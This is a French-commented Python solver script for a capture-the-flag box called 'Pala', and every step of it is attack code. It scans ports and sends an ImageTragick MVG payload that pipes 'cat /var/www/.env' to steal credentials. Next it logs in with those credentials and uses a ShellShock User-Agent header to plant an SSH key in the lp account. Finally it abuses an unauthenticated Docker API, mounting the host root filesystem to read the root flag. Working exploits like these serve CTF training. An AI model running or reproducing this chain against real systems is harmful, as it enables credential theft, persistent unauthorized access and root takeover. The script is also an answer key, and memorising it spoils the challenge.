#!/usr/bin/env python3
"""Solveur Pala

Usage : python3 solve.py [host] [shop] [legacy] [ssh] [docker]
Défauts : 127.0.0.1 19500 19501 19502 19503
Sur l'instance (VPN) : python3 solve.py <host> 80 8080 22 2375
"""
import base64
import http.cookiejar
import json
import os
import re
import socket
import subprocess
import sys
import tempfile
import urllib.parse
import urllib.request

HOST = sys.argv[1] if len(sys.argv) > 1 else "127.0.0.1"
P_SHOP = int(sys.argv[2]) if len(sys.argv) > 2 else 19500
P_LEGACY = int(sys.argv[3]) if len(sys.argv) > 3 else 19501
P_SSH = int(sys.argv[4]) if len(sys.argv) > 4 else 19502
P_DOCKER = int(sys.argv[5]) if len(sys.argv) > 5 else 19503

SHOP = "http://%s:%d" % (HOST, P_SHOP)
LEGACY = "http://%s:%d" % (HOST, P_LEGACY)


def step(n, msg):
    print("[%02d] %s" % (n, msg))


def get(url, headers=None):
    req = urllib.request.Request(url, headers=headers or {})
    return urllib.request.urlopen(req, timeout=15).read().decode("utf-8", "replace")


def main():
    step(1, "scan des ports publiés (kiosque, portail, SSH, Docker)")
    for label, port in (("kiosque", P_SHOP), ("portail", P_LEGACY),
                        ("ssh", P_SSH), ("docker", P_DOCKER)):
        sock = socket.socket()
        sock.settimeout(3)
        try:
            sock.connect((HOST, port))
            print("     %-8s %s:%d ouvert" % (label, HOST, port))
        except OSError:
            print("     %-8s %s:%d fermé" % (label, HOST, port))
        finally:
            sock.close()
    step(2, "empreinte du kiosque")
    info = json.loads(get(SHOP + "/api/version"))
    print("     service=%s converter=%s engine=%s"
          % (info.get("service"), info.get("converter"), info.get("engine")))

    step(3, "upload MVG piégé (ImageTragick)")
    mvg = b"""push graphic-context
fill 'url(https://pala.invalid/|cat /var/www/.env)'
pop graphic-context
"""
    body = json.dumps({"name": "catalogue.mvg",
                       "data_b64": base64.b64encode(mvg).decode()}).encode()
    req = urllib.request.Request(SHOP + "/upload", data=body,
                                 headers={"Content-Type": "application/json"})
    res = json.loads(urllib.request.urlopen(req, timeout=30).read())
    leaked = res.get("converter_stdout", "")
    if "PORTAL_PASS" not in leaked:
        raise SystemExit("[-] fuite .env absente: %r" % res)

    step(4, "lecture de /var/www/.env")
    env = dict(re.findall(r"^([A-Z_]+)=(.*)$", leaked, re.M))
    user, password = env["PORTAL_USER"], env["PORTAL_PASS"]
    print("     PORTAL_USER=%s PORTAL_PASS=%s" % (user, password))

    step(5, "authentification sur le portail legacy")
    cj = http.cookiejar.CookieJar()
    op = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))
    data = urllib.parse.urlencode({"user": user, "password": password}).encode()
    op.open(urllib.request.Request(LEGACY + "/login", data=data), timeout=15)
    print("     cookie=%s" % ", ".join(c.name for c in cj))

    step(6, "génération d'une paire de clés et injection ShellShock")
    tmp = tempfile.mkdtemp(prefix="pala-")
    key = os.path.join(tmp, "id_ed25519")
    subprocess.run(["ssh-keygen", "-t", "ed25519", "-N", "", "-f", key, "-q"],
                   check=True)
    pub = open(key + ".pub").read().strip()
    inject = ("H=$(getent passwd lp | cut -d: -f6); mkdir -p $H/.ssh; "
              "printf '%%s\\n' '%s' > $H/.ssh/authorized_keys; "
              "chmod 700 $H/.ssh; chmod 600 $H/.ssh/authorized_keys; echo $H"
              % (pub,))
    req = urllib.request.Request(LEGACY + "/cgi-bin/status.cgi",
                                 headers={"User-Agent": "() { :;}; " + inject})
    out = op.open(req, timeout=15).read().decode()
    home = out.strip().splitlines()[-1]
    step(7, "home réel du compte lp: %s" % home)
    step(8, "clé publique déposée dans %s/.ssh/authorized_keys" % home)

    step(9, "connexion SSH lp")
    ssh_base = ["ssh", "-i", key, "-p", str(P_SSH),
                "-o", "StrictHostKeyChecking=no",
                "-o", "UserKnownHostsFile=/dev/null",
                "-o", "BatchMode=yes", "lp@" + HOST]

    def run(cmd):
        return subprocess.run(ssh_base + [cmd], capture_output=True,
                              text=True, timeout=30).stdout.strip()

    print("     " + run("id"))

    step(10, "API Docker locale: create (bind /:/host)")
    payload = json.dumps({"Image": "alpine", "Binds": ["/:/host"],
                          "Cmd": ["cat", "/host/root/root.txt"]})
    created = run("curl -s -X POST http://127.0.0.1:2375/containers/create "
                  "-H 'Content-Type: application/json' -d '%s'" % payload)
    cid = json.loads(created)["Id"]
    print("     container=%s" % cid)

    step(11, "start du conteneur -> lecture du flag")
    started = run("curl -s -X POST http://127.0.0.1:2375/containers/%s/start"
                  % cid)
    out = json.loads(started)
    flag = out.get("stdout", "").strip()
    print("     " + flag)
    m = re.search(r"NCTF\{[^}]+\}", flag)
    if not m:
        raise SystemExit("[-] flag introuvable dans %r" % out)
    print("\n[+] FLAG: %s" % m.group(0))
    return 0


if __name__ == "__main__":
    sys.exit(main())
